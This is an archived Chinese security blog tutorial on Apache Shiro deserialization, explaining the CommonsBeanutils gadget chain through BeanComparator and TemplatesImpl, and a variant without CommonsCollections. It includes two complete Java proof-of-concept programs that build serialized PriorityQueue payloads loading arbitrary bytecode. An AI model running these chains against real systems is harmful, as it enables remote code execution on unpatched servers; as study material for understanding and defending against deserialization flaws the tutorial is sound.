---
title: shiro反序列化
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/01/29/shiro%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2024-01-28'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: shiro反序列化0.前置知识JavaBean如果一个class满足以下条件 12若干private实例字段；通过public方法来读写实例字段。 例如 123456789101112public class bean { private
  String name; public String getName() { r...
license: 版权归原作者所有
content_hash: sha256:bb8d610d5b6764648933d4b7e6f34aa9b759ecdfd947d7a9d91a711b0602398d
---

> **原文标题**：shiro反序列化
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/01/29/shiro%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2024-01-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0.前置知识

### JavaBean

如果一个class满足以下条件

```
若干private实例字段；
通过public方法来读写实例字段。
```

例如

```java
public class bean {
    private String name;

    public String getName() {
        return name;
    }

    public void setName(String name) {
        this.name = name;
    }
}
```

那么这种`class`被称为`JavaBean`

### Apache Commons Beanutils

是 Apache Commons 工具集下的另一个项目，它提供了对普通Java类对象（也称为JavaBean）的一些操作方法

BeanUtils：主要提供了对于 JavaBean 进行各种操作，比如对象，属性复制等等，自动转换数据类型。
PropertyUtils：用处大致与 BeanUtils 相同，但是如果类型不能自动转换会抛异常。
CollectionUtils ：集合处理类，集合类型转化，取交集、并集等方法。
ConvertUtils：数据类型转换类，BeanUtils 的自动类型转换就要到了它。

### PropertyUtils

提供了一个方法 PropertyUtils.getProperty，可以通过类和类里面成员的名字去直接调用javabean的getter方法

## 1.CommonsBeanutils

在CommonsBeanutils包里面存在了一个类BeanComparator，然后给存在一个方法compare

```java
public int compare(Object o1, Object o2) {
       if (this.property == null) {
           return this.comparator.compare(o1, o2);
       } else {
           try {
               Object value1 = PropertyUtils.getProperty(o1, this.property);
               Object value2 = PropertyUtils.getProperty(o2, this.property);
               return this.comparator.compare(value1, value2);
           } catch (Exception var5) {
               throw new ClassCastException(var5.toString());
           }
       }
   }
```

可以看到调用了这个getProperty方法，可以调用一个getter方法

在TemplatesImpl里面存在一个get方法getOutputProperties()

```java
public synchronized Properties getOutputProperties() {
       try {
           return newTransformer().getOutputProperties();
       }
       catch (TransformerConfigurationException e) {
           return null;
       }
   }
```

会触发newnewTransformer方法，可以执行任意字节码

### poc

```java
public class shiroCB1 {
    public static void main(String[] args) throws Exception {
        //创建TemplateImpl
        TemplatesImpl templates = new TemplatesImpl();
        Class tc = templates.getClass();
        Field nameField = tc.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"aaa");
        Field bytecodesField = tc.getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        byte[] code = Files.readAllBytes(Paths.get("D:\\Desktop\\ctf\\src\\main\\java\\org\\example\\CC\\hello.class"));//加载恶意字节码
        byte[][] codes = {code};
        bytecodesField.set(templates,codes);
        Field tfactoryField = tc.getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates,new TransformerFactoryImpl());
        BeanComparator beanComparator = new BeanComparator("outputProperties",new AttrCompare());

        TransformingComparator transformingComparator = new TransformingComparator(new ConstantTransformer(1));
        //实例化优先队列
        PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);
        priorityQueue.add(templates);
        priorityQueue.add(2);
        Class c = priorityQueue.getClass();
        Field comparatorField = c.getDeclaredField("comparator");
        comparatorField.setAccessible(true);
        comparatorField.set(priorityQueue,beanComparator);
        //通过反射强制将优先队列内的两个正常类转换成恶意类
        serialize(priorityQueue);
        unserialize("ser.bin");
    }
    public static void serialize(Object obj) throws Exception {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

### 调试分析

首先触发了PriorityQueue的readobject方法

调试下来，然后触发compare

![image-20240129153205536](./images/01.webp)

然后就是常规的任意字节码执行

## 2.serialVersionUID

在两个不同的版本的库里面如果都存在同一个类，可是类的方法和属性发生了变化，导致不能兼容出现隐患。因此java在序列化的时候会计算出一个serialVersionUID，在反序列化的时候，根据当前的环境计算出一个serialVersionUID值，如果和数据流中的serialVersionUID不相同，就不会继续序列化下去抛出

## 3.CommonsBeanutils无依赖

当我们没有传入BeanComparator的参数的时候，默认情况下调用的是org.apache.commons.collections.comparators.ComparableComparator，

![image-20240129164439208](./images/02.webp)

由于有些shiro中没有添加CC的依赖，不存在ComparableComparator,所以我们普通的链子是不能直接完成rce的，我们需要在寻找一个不依赖CC的类使用。

在java.lang.String类下面存在一个类CaseInsensitiveComparator

```java
private static class CaseInsensitiveComparator
           implements Comparator<String>, java.io.Serializable {
       // use serialVersionUID from JDK 1.2.2 for interoperability
       private static final long serialVersionUID = 8575799808933029326L;

       public int compare(String s1, String s2) {
           int n1 = s1.length();
           int n2 = s2.length();
           int min = Math.min(n1, n2);
           for (int i = 0; i < min; i++) {
               char c1 = s1.charAt(i);
               char c2 = s2.charAt(i);
               if (c1 != c2) {
                   c1 = Character.toUpperCase(c1);
                   c2 = Character.toUpperCase(c2);
                   if (c1 != c2) {
                       c1 = Character.toLowerCase(c1);
                       c2 = Character.toLowerCase(c2);
                       if (c1 != c2) {
                           // No overflow because of numeric promotion
                           return c1 - c2;
                       }
                   }
               }
           }
           return n1 - n2;
       }
```

我们可以利用他传递链子

### poc

```java
public class shiroCB {
    public static void main(String[] args) throws Exception {
        TemplatesImpl templates = new TemplatesImpl();

        Class tc = templates.getClass();
        Field nameField = tc.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"aaa");

        Field bytecodesField = tc.getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        byte[] code = Files.readAllBytes(Paths.get("D:\\Desktop\\ctf\\src\\main\\java\\org\\example\\CC\\hello.class"));
        byte[][] codes = {code};
        bytecodesField.set(templates,codes);

        Field tfactoryField = tc.getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates,new TransformerFactoryImpl());

        final BeanComparator beanComparator = new BeanComparator(null,String.CASE_INSENSITIVE_ORDER);
//        TransformingComparator  transformingComparator = new TransformingComparator(new ConstantTransformer(1));

        final PriorityQueue priorityQueue = new PriorityQueue(2,beanComparator);
        priorityQueue.add("1");
        priorityQueue.add("1");

        Field compare = beanComparator.getClass().getDeclaredField("property");
        compare.setAccessible(true);
        compare.set(beanComparator,"outputProperties");

        Field property = priorityQueue.getClass().getDeclaredField("queue");
        property.setAccessible(true);
        property.set(priorityQueue,new Object[]{templates,templates});

        serialize(priorityQueue);
        unserialize("ser.bin");
    }
    public static void serialize(Object obj) throws Exception {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

## 4.CommonsCollections

在[java反序列化_CC链](https://asal1n.github.io/2024/01/28/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96_CC%E9%93%BE/)里面已经讲述过了，这里不细说
